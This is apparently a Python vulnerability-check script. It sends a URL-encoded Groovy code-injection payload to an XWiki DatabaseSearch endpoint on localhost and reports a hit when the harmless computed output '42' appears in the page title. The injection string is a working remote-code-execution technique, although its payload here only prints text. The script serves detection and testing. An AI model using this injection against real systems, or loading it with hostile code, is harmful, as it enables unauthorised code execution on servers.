import requests
from bs4 import BeautifulSoup

url="http://127.0.0.1:12345"
base_url=f'{url}/xwiki/bin/get/Main/DatabaseSearch?outputSyntax=plain&text=%7D%7D%7D%7B%7Basync%20async%3Dfalse%7D%7D%7B%7Bgroovy%7D%7Dprintln%28%22Hello%20from%22%20%2B%20%22%20search%20text%3A%22%20%2B%20%2823%20%2B%2019%29%29%7B%7B%2Fgroovy%7D%7D%7B%7B%2Fasync%7D%7D%20'

response = requests.get(base_url)
soup = BeautifulSoup(response.text, "html.parser")
if soup.title and "Hello from search text:42" in soup.title.string:
    print(f"На сервере {url} обнаружена уявзимость")